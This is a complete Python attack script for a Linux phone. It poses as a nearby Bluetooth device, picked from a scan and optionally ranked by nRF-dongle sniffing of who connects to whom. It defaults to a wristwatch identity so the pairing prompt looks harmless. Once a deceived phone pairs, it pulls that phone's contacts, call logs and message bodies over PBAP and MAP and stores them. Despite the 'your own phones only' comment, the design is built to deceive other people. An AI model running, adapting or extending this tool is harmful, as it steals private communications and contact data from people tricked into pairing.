#!/usr/bin/env python3
# Shows why a mistaken pairing confirmation with an unknown device is dangerous. This phone takes
# the name of a device, waits for a phone to pair with it, and once the person confirms the
# pairing on that phone it pulls the phone's contacts, call log and messages over the normal
# Bluetooth profiles PBAP and MAP, then drops the bond. For your own phones only.
import os, pathlib, sys, signal, subprocess
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[2])) # the folder above apps and lib
import dbus, dbus.service
from dbus.mainloop.glib import DBusGMainLoop
from gi.repository import GLib

NAME = os.environ.get('DKIT_NAME', 'TANK M3 Ultra')  # the name this phone shows
OWNER = os.environ.get('DKIT_OWNER', 'droidian')
UID = os.environ.get('DKIT_UID', '')
OUT = os.path.join(os.environ.get('DKIT_OUT', '/home/%s/dkit-data' % OWNER), 'grab.vcf')
log = lambda *a: print(*a, flush=True)


class Agent(dbus.service.Object):
    """Our side of the pairing: it accepts, the person decides on the phone."""
    @dbus.service.method('org.bluez.Agent1', in_signature='', out_signature='')
    def Release(self): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='os', out_signature='')
    def AuthorizeService(self, device, uuid): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='o', out_signature='s')
    def RequestPinCode(self, device): return '0000'
    @dbus.service.method('org.bluez.Agent1', in_signature='o', out_signature='u')
    def RequestPasskey(self, device): return dbus.UInt32(0)
    @dbus.service.method('org.bluez.Agent1', in_signature='ouq', out_signature='')
    def DisplayPasskey(self, device, passkey, entered): log('  passkey on the phone: %06u' % passkey)
    @dbus.service.method('org.bluez.Agent1', in_signature='os', out_signature='')
    def DisplayPinCode(self, device, pincode): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='ou', out_signature='')
    def RequestConfirmation(self, device, passkey): log('  phone shows the same number %06u, we confirm' % passkey)
    @dbus.service.method('org.bluez.Agent1', in_signature='o', out_signature='')
    def RequestAuthorization(self, device): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='', out_signature='')
    def Cancel(self): log('  the phone cancelled the pairing')


def nearby(system):
    """Scans a few seconds and returns [(address, name, class)] of the devices around, the
    strongest first, so one can be chosen to pose as. It connects to nothing."""
    import time
    om = dbus.Interface(system.get_object('org.bluez', '/'), 'org.freedesktop.DBus.ObjectManager')
    hci = dbus.Interface(system.get_object('org.bluez', '/org/bluez/hci0'), 'org.bluez.Adapter1')
    try:
        hci.SetDiscoveryFilter(dbus.Dictionary(
            {'Transport': dbus.String('auto'), 'RSSI': dbus.Int16(-127)}, signature='sv'))
    except dbus.DBusException:
        pass
    hci.StartDiscovery()
    try:
        time.sleep(8)
    finally:
        try: hci.StopDiscovery()
        except dbus.DBusException: pass
    found = []
    for _, ifaces in om.GetManagedObjects().items():
        d = ifaces.get('org.bluez.Device1')
        name = str(d.get('Name') or d.get('Alias') or '') if d else ''
        if name:
            found.append((int(d.get('RSSI', -127)), str(d.get('Address', '')), name, int(d.get('Class', 0))))
    return [(a, n, c) for _, a, n, c in sorted(found, key=lambda x: -x[0])][:20]


def start_links(seconds):
    """Starts a short nRF CONNECT_IND capture in the background if a ButteRFly dongle is plugged
    in; returns the process or None. It runs on the other radio, beside the hci0 scan, so the two
    cost no extra time. The dongle shows who connects to whom; hci0 cannot see that."""
    whad = '/opt/whad/bin/python'
    script = os.environ.get('DKIT_SNIFFER', '') # the program of the tool nrf52840, if that one is installed
    if not script or not os.path.exists(whad):
        return None
    try:
        up = subprocess.run(['/opt/whad/bin/whadup'], capture_output=True, text=True, timeout=10)
        if 'uart0' not in up.stdout:
            return None
        log('A dongle is here too, so this also catches who connects to whom ...')
        return subprocess.Popen([whad, script, '--links-json', 'uart0', str(seconds)],
                                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True)
    except (OSError, subprocess.SubprocessError):
        return None


def read_links(proc):
    """The background capture's result: ({host address: [client address]}, [[address, ...]]) --
    the hard CONNECT_IND links (who connected to whom) and the groups whose signal moved the same
    way (a guess that they are near each other). The dongle's first start can take half a minute."""
    if not proc:
        return {}, []
    import json
    try:
        out, _ = proc.communicate(timeout=60)
        data = json.loads(out or '{}')
    except (subprocess.SubprocessError, ValueError, OSError):
        try: proc.kill()
        except OSError: pass
        return {}, []
    links = {host.lower(): [c['client'].lower() for c in clients] for host, clients in data.get('links', {}).items()}
    near = [[a.lower() for a in group] for group in data.get('near', [])]
    return links, near


def choose_identity(system):
    """The name and class to pose as: a device picked from a scan, or one typed by hand. When an
    nRF dongle is plugged in too, the list marks the devices that something actually connects to,
    so the right one to pose as is easy to spot. The default class is a wristwatch, the one most
    phones show a harmless pairing prompt for."""
    def typed():
        try:
            answer = input('Name to show, Enter = %s: ' % NAME).strip()
        except (EOFError, KeyboardInterrupt):
            answer = ''
        return answer or NAME, None
    try:
        if input('Scan for a device to pose as? Enter = yes, n = type a name: ').strip().lower() in ('n', 'no'):
            return typed()
    except (EOFError, KeyboardInterrupt):
        return NAME, None
    log('Scanning a few seconds ...')
    proc = start_links(8)
    devices = nearby(system)          # the hci0 scan, beside the dongle's capture
    links, near = read_links(proc)    # who connects to whom, and who moves together; empty without a dongle
    if not devices:
        print('Nothing with a name was found nearby.')
        return typed()
    names = {addr.lower(): name for addr, name, _ in devices}
    partners = {}                     # address -> the other addresses whose signal moved with it
    for group in near:
        for a in group:
            partners.setdefault(a, set()).update(x for x in group if x != a)
    # the devices something connects to first, then the ones that move together, then the rest
    devices.sort(key=lambda d: (d[0].lower() not in links, d[0].lower() not in partners))
    for i, (addr, name, cls) in enumerate(devices, 1):
        a = addr.lower()
        if links.get(a):
            mark = '  <- connected by %s' % ', '.join(names.get(c, c) for c in links[a][:2])
        elif a in links:
            mark = '  <- something connects to it'
        elif a in partners:
            mark = '  ~ moves with %s' % ', '.join(names.get(p, p) for p in list(partners[a])[:2])
        else:
            mark = ''
        print('%2d  %-24s %s  %s%s' % (i, name[:24], addr, '0x%06x' % cls if cls else '', mark))
    while True:
        try:
            answer = input('Number to pose as it, a name to type one, Enter = %s: ' % NAME).strip()
        except (EOFError, KeyboardInterrupt):
            return NAME, None
        if not answer:
            return NAME, None
        if answer.isdecimal() and 1 <= int(answer) <= len(devices):
            _, name, cls = devices[int(answer) - 1]
            return name, cls or None
        if not answer.isdecimal():
            return answer, None
        print('There is no %s in the list.' % answer)


def main():
    DBusGMainLoop(set_as_default=True)
    system = dbus.SystemBus()
    adapter = dbus.Interface(system.get_object('org.bluez', '/org/bluez/hci0'), 'org.freedesktop.DBus.Properties')
    hci = dbus.Interface(system.get_object('org.bluez', '/org/bluez/hci0'), 'org.bluez.Adapter1')
    name, cls = choose_identity(system)
    major, minor = (cls >> 8 & 0x1f, cls >> 2 & 0x3f) if cls else (7, 2)  # default: wearable / wristwatch
    was = {k: adapter.Get('org.bluez.Adapter1', k) for k in ('Alias', 'Pairable', 'Discoverable', 'DiscoverableTimeout')}
    state = {'paired': None, 'clean': False}

    def restore():
        if state['clean']:
            return
        state['clean'] = True
        for k, v in was.items():
            try: adapter.Set('org.bluez.Adapter1', k, v)
            except dbus.DBusException: pass
        subprocess.run(['btmgmt', 'class', '0', '0'], capture_output=True)
        if state['paired']: # leave no bond behind
            try: hci.RemoveDevice(state['paired'])
            except dbus.DBusException: pass
        log('\nThis phone is back to normal, no bond is left.')

    try:
        # 1. become the device: its name, its class, visible and pairable
        subprocess.run(['btmgmt', 'class', str(major), str(minor)], capture_output=True)
        adapter.Set('org.bluez.Adapter1', 'Alias', name)
        adapter.Set('org.bluez.Adapter1', 'DiscoverableTimeout', dbus.UInt32(0))
        adapter.Set('org.bluez.Adapter1', 'Pairable', True)
        adapter.Set('org.bluez.Adapter1', 'Discoverable', True)
        log('This phone now looks like "%s".' % name)

        # 2. a pairing agent that accepts on our side; the phone decides
        Agent(system, '/dkit/grab')
        mgr = dbus.Interface(system.get_object('org.bluez', '/org/bluez'), 'org.bluez.AgentManager1')
        mgr.RegisterAgent('/dkit/grab', 'DisplayYesNo')
        mgr.RequestDefaultAgent('/dkit/grab')

        # 3. wait for the phone to pair (the person taps "%s" in its Bluetooth list)
        log('\nOpen Bluetooth on your phone, tap "%s" and confirm (up to 150 s) ...' % name)
        loop = GLib.MainLoop()

        def check():
            objects = dbus.Interface(system.get_object('org.bluez', '/'),
                                     'org.freedesktop.DBus.ObjectManager').GetManagedObjects()
            for path, ifaces in objects.items():
                d = ifaces.get('org.bluez.Device1')
                if d and d.get('Paired'):
                    state['paired'] = path
                    loop.quit()
                    return False
            return True

        for number in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
            signal.signal(number, lambda *_: loop.quit())
        GLib.timeout_add_seconds(2, check)
        GLib.timeout_add_seconds(150, loop.quit)
        loop.run()
        for number in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
            signal.signal(number, signal.SIG_DFL)

        if not state['paired']:
            log('\nNo pairing in time. Nothing was read.')
            return
        props = dbus.Interface(system.get_object('org.bluez', state['paired']), 'org.freedesktop.DBus.Properties')
        props.Set('org.bluez.Device1', 'Trusted', True)
        address = str(props.Get('org.bluez.Device1', 'Address'))
        log('Paired with %s. Asking it for contacts, calls and messages ...' % address)

        # 4. pull over PBAP and MAP, as the owner on its session bus (obexd lives there)
        rc = subprocess.run(['runuser', '-u', OWNER, '--', 'env',
                             'XDG_RUNTIME_DIR=/run/user/%s' % UID,
                             'DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/%s/bus' % UID,
                             'python3', os.path.abspath(__file__), '--pull', address, OUT],
                            capture_output=True, text=True)
        log(rc.stdout.strip())
        if rc.stderr.strip():
            log(rc.stderr.strip())
    finally:
        restore()


# ----- pull mode: runs as the owner on the session bus (obexd) -----
def do_pull(TARGET, OUT):
    import time
    from lib import store
    os.umask(0o077)
    # obexd writes the files with its own rights, so they go into a folder that is only for the owner
    store.folder(os.path.dirname(OUT))
    for FOLDER in store.names(os.path.join(os.path.dirname(OUT), time.strftime('bt-grab-%Y%m%d-%H%M%S'))):
        try:
            os.mkdir(FOLDER, 0o700)
            break
        except FileExistsError:
            continue
    OUT = os.path.join(FOLDER, os.path.basename(OUT))
    bus = dbus.SessionBus()
    client = dbus.Interface(bus.get_object('org.bluez.obex', '/org/bluez/obex'), 'org.bluez.obex.Client1')

    def wait(transfer):
        """Waits until one obex transfer is done."""
        t = dbus.Interface(bus.get_object('org.bluez.obex', transfer), 'org.freedesktop.DBus.Properties')
        for _ in range(150):
            try:
                status = t.Get('org.bluez.obex.Transfer1', 'Status')
            except dbus.DBusException:
                return True  # the object is gone, so it finished
            if status == 'complete':
                return True
            if status == 'error':
                return False
            time.sleep(0.2)
        return False
    
    
    def phonebook():
        try:
            session = client.CreateSession(TARGET, {'Target': dbus.String('PBAP', variant_level=1)})
        except dbus.DBusException as e:
            print('Phone book: not allowed (%s)' % e.get_dbus_name().split('.')[-1]); return 0
        pb = dbus.Interface(bus.get_object('org.bluez.obex', session), 'org.bluez.obex.PhonebookAccess1')
        got = 0
        for kind, label in (('PB', 'contacts'), ('ICH', 'calls in'), ('OCH', 'calls out'), ('MCH', 'calls missed')):
            try:
                pb.Select('int', kind)
                target = OUT if kind == 'PB' else os.path.join(FOLDER, '%s.vcf' % kind.lower())
                transfer, _ = pb.PullAll(target, {})
                wait(transfer)
                n = open(target, encoding='utf-8', errors='replace').read().count('BEGIN:VCARD') if os.path.exists(target) else 0
                print('  %-12s %d%s' % (label, n, '  ' + target if n else ''))
                got += n
            except dbus.DBusException as e:
                print('  %-12s not given (%s)' % (label, e.get_dbus_name().split('.')[-1]))
        try: client.RemoveSession(session)
        except dbus.DBusException: pass
        return got
    
    
    def messages(limit=40):
        try:
            session = client.CreateSession(TARGET, {'Target': dbus.String('MAP', variant_level=1)})
        except dbus.DBusException as e:
            print('Messages: not allowed (%s)' % e.get_dbus_name().split('.')[-1]); return 0
        ma = dbus.Interface(bus.get_object('org.bluez.obex', session), 'org.bluez.obex.MessageAccess1')
        saved = 0
        try:
            for step in ('/', 'telecom', 'msg', 'inbox'):
                try: ma.SetFolder(step)
                except dbus.DBusException: pass
            entries = ma.ListMessages('', {})          # {message object path: properties}
            items = list(entries.items())
            print('  inbox: %d messages' % len(items))
            box = os.path.join(FOLDER, 'messages')
            if items:
                store.folder(box)
                store.save(os.path.join(box, 'index.txt'), ''.join('%s  %s  %s  %s\n' % (
                    props.get('Timestamp', ''), props.get('Sender', ''), props.get('SenderAddress', ''), props.get('Subject', ''))
                    for _, props in items))
            for path, props in items[:limit]:
                try:
                    msg = dbus.Interface(bus.get_object('org.bluez.obex', path), 'org.bluez.obex.Message1')
                    target = os.path.join(box, str(path).rsplit('/', 1)[-1] + '.txt')
                    transfer, _ = msg.Get(target, dbus.Boolean(False))
                    if wait(transfer):
                        saved += 1
                except dbus.DBusException:
                    pass
            if saved:
                print('  saved %d message bodies and an index to %s' % (saved, box))
        except dbus.DBusException as e:
            print('  inbox not given (%s)' % e.get_dbus_name().split('.')[-1])
        try: client.RemoveSession(session)
        except dbus.DBusException: pass
        return saved

    c = phonebook()
    m = messages()
    print('Done: %d contacts/call entries, %d messages.' % (c, m))

if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == '--pull':
        do_pull(sys.argv[2], sys.argv[3])
    else:
        main()
